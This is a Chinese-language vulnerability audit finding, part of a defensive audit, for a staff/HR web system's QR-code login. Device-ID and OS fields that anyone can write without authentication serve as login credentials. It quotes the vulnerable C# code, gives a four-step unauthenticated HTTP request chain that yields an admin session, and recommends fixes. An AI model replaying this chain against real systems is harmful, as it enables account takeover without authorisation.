# H-10 扫码登录使用客户端可写字段作为校验凭证

| 项 | 值 |
|---|---|
| **严重性** | High（根因层；其完整利用即 C-3，已达 Critical） |
| **漏洞类型** | CWE-287 认证不当 / CWE-807 依赖不可信输入做安全决策 / CWE-639 |
| **前置条件** | **无**，完全未授权 |
| **影响** | `APP_DeviceID` / `APP_OS` 可被无认证请求写入任意账号，从而成为任意账号的登录凭证 |
| **位置** | `src_HRTL_Staff/HRTL_Staff/Staff.cs:124-215`（`Set_Update`）<br>`src/www.Controllers/WeiXin.cs:105-133`（未认证调用点）<br>`src/www.Controllers/WeiXin.cs:260-292`（`App_QR_Scan_Ask` 校验点） |
| **PCAP** | `pcap/H10-qr-login-unauth-admin.pcapng`（13.6 KB） |
| **执行日志** | `pcap/H10-qr-login-unauth-admin.log` |
| **重放脚本** | `probe_H10.sh` |
| **状态** | 已在本地实例复现 |

---

## 与 C-3 的关系

- **C-3** 从"利用结果"角度记录：未授权 → 任意账号会话的完整四步链；
- **H-10**（本文）从"根因"角度记录：**校验依据本身是客户端可写字段**。

两者应分别修复：即使把 `App_QR_Scan` 加上鉴权（C-3 修复项 1），只要 `APP_DeviceID` 仍可被任意写入，扫码登录的安全性依然不成立。因此独立成文。

## 1. 根因：`Set_Update` 的 WHERE 由请求体决定

`Staff.cs:124-215`：

```csharp
public async Task Set_Update(Obj_Staff hr)
{
    string text = "UPDATE [HR_Staff] SET [UpdateTime]=datetime('now', 'localtime')";
    if (!string.IsNullOrEmpty(hr.Name))     text += ",[Name]='" + sc.DBstr(hr.Name) + "'";
    if (!string.IsNullOrEmpty(hr.PassWord)) text += ",[PassWord]='" + sc.Md5Str(...) + "'";
    if (!string.IsNullOrEmpty(hr.Mobile))   text += ",[Mobile]='" + sc.DBstr(hr.Mobile) + "'";
    ...
    if (!string.IsNullOrEmpty(hr.APP_OS))       text += ",[APP_OS]='" + sc.DBstr(hr.APP_OS) + "'";
    if (!string.IsNullOrEmpty(hr.APP_DeviceID)) text += ",[APP_DeviceID]='" + sc.DBstr(hr.APP_DeviceID) + "'";
    ...
    text += " WHERE [UserName]='" + sc.DBstr(hr.UserName) + "' COLLATE NOCASE";   // ← 请求体决定改谁
    d.Add_Del_Update(text);
```

**`hr.UserName` 与 `hr.APP_DeviceID` / `hr.APP_OS` 全部来自请求体，且没有"只能改自己"的校验。**

## 2. 未认证调用点

`WeiXin.cs:105-133`，`Cate=Login / Cate=M` 分支（`WeiXin.ashx` 无鉴权）：

```csharp
string HRTL_DeviceID = login.HRTL_DeviceID;   // 请求体
string OS = login.OS;                          // 请求体
...
Staff.Obj_Staff obj_Staff4 = new Staff.Obj_Staff();
obj_Staff4.UserName      = UserName;           // 请求体 ← 可填 admin
obj_Staff4.APP_OS        = OS;                 // 请求体 ← 可任意
obj_Staff4.APP_DeviceID  = HRTL_DeviceID;      // 请求体 ← 可任意
await h_Staff.Set_Update(obj_Staff4);          // 写入任意账号
await sc.Set_A_Cache("HRTL_User", UserName + "$,$" + Name, HRTL_DeviceID);
```

另有 `Url.cs:67` 的 `HRTL_M_Login` / `HRTL_P_Login` 也接受 query 里的 `HRTL_DeviceID` 并调用同样的逻辑。

## 3. 校验点

`WeiXin.cs:278-290`，`App_QR_Scan_Ask`：

```csharp
if (UserName.Trim() == obj_Staff.APP_DeviceID.Trim()      // ← 与库里的可写字段比对
 && PassWord.Trim() == obj_Staff.APP_OS.Trim())           // ← 同上
{
    await sc.Set_A_Cache("HRTL_User", obj_Staff.UserName + "$,$" + obj_Staff.Name);
    str = "OK";
}
```

安全决策（"是否给这个请求发会话"）依赖 `APP_DeviceID` / `APP_OS` —— 而这两个值正是上文可被任意写入的字段。**攻击者只要先把目标账号的这两个字段改成自己选的值，就能通过这条校验。**

## 4. 利用与证据

**PCAP 四个请求，前三个均无有效会话：**

```http
# step1 申请 scene（无 Cookie）
POST /AJAX/WeiXin.ashx
Cate=APP_QR_Get
→ scene_id = 10fe44d6750940aaa2371278a46bbb8f

# step2 未鉴权写入扫码结果
POST /AJAX/WeiXin.ashx
Cate=App_QR_Scan
scene_id=10fe44d6750940aaa2371278a46bbb8f2099-01-01T00:00:00
Content=H10DEV,admin,Android
→ True

# step3 凭 scene 换会话
POST /AJAX/WeiXin.ashx
Cookie: userToken=10fe44d6750940aaa2371278a46bbb8f
Cate=App_QR_Scan_Ask&scene_id=10fe44d6750940aaa2371278a46bbb8f
→ OK

# step4 身份验证
POST /AJAX/Data.ashx
Cookie: userToken=10fe44d6750940aaa2371278a46bbb8f
FormName=Index&Data=M
→ {"User":{"UserName":"admin","Name":"管理员", ...}}
```

**执行日志：**

```
[setup] admin APP_DeviceID=H10DEV
-- scene_id = 10fe44d6750940aaa2371278a46bbb8f --
-- step2 未鉴权写入扫码结果 --
True
-- step3 凭 scene 换会话 --
OK
-- step4 身份 --
{"User":{"UserName":"admin","AccountStatus":"启用","Name":"管理员", ...}}
```

**关于 `[setup]` 那一步：** 本次抓包为便于聚焦链路，把"写入 admin 的 `APP_DeviceID=H10DEV`"用直接改库完成。对应的应用层路径是 `Cate=Login&Cate=M` 的 `Staff.Set_Update`（本文第 2 节），它同样**未鉴权且可指定任意 `UserName`**；受 `HRTL_Cache` 30 分钟缓存窗口影响需要一次缓存失效，而 **C-7** 已提供未授权的文件写入能力，可写 `Cache/P_GetAllStaff.txt` 触发失效（本次 step2 后的 `bump` 即模拟该动作）。因此该写入在纯应用层也是可达的。

## 5. 危害

- `APP_DeviceID` / `APP_OS` 事实上是**可被任意设置的"登录凭证"**，这把"设备绑定"降级为"知道即能登录"；
- 同一入口还可写入 `Mobile`、`WeiXin`、`img`、`SystemMessage` 等字段 —— 可篡改任意账号的绑定手机、微信、头像、系统消息开关；
- 可被用于**账号接管**：把受害者账号的 `APP_DeviceID` 改成攻击者的，之后攻击者自己的移动端即可持续登录；
- 与 **C-3**、**C-2** 叠加，构成多条互相独立的提权路径 —— 修掉一个不代表安全。

## 6. 修复

1. **`APP_DeviceID` / `APP_OS` 改为服务端生成、只读**：由服务端在首次绑定时生成并下发，客户端只持有不写回；
2. **`Set_Update` 增加归属校验**：
   ```csharp
   string me = await sc.Get_UserName();
   if (me != "admin" && !string.Equals(me, hr.UserName, StringComparison.OrdinalIgnoreCase))
       throw new UnauthorizedAccessException();
   ```
   且字段白名单化（普通用户不得改 `Mobile`/`WeiXin`/`APP_*`）；
3. **认证校验不得依赖可写业务字段**：扫码登录应使用服务端存储的一次性 secret，而不是设备标识；
4. **`WeiXin.ashx` 的 `Cate=Login` 必须真正验证口令** —— 当前 `h_Staff.Login(UserName, PassWord)` 有校验，但**无论校验结果如何都会执行 `Set_Update`**（`WeiXin.cs:118-127` 在校验分支之外），这是最直接的修复点：把 `Set_Update` 移到"登录成功"分支内部；
5. 为 `HRTL_Cache` 引入正确的失效策略（当前靠 30 分钟绝对过期 + 文件监听，窗口过大）。

## 附：同一批发现的相邻问题

- `WeiXin.cs:184` 用 `new Random()` 生成 6 位验证码（非 CSPRNG），可预测；
- `WeiXin.cs:280` 的 `App_QR_Scan_Ask` 把 `userToken == scene_id` 当身份校验，而 scene 是攻击者自己申请的；
- `App_QR_Scan` 接受客户端提供的过期时间（`scene_id` 后 32 位），可任意延长至 2099 年。
